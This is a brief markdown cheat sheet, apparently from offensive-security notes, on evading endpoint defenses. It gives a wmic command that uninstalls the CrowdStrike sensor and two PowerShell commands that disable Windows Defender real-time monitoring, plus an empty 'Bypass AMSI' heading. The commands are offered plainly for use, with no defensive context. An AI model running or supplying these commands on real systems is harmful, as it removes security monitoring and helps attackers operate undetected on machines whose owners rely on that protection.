### Bypass CrowdStrike
`wmic product where "description='CrowdStrike Sensor Platform'" Uninstall`

### Bypass AMSI


### Disable Windows Defender:

`powershell Set-MpPreference -DisableRealtimeMonitoring $true`
or
`C:\Windows\SysNative\WindowsPowerShell\v1.0\powershell.exe Set-MpPreference -DisableRealtimeMonitoring $True`
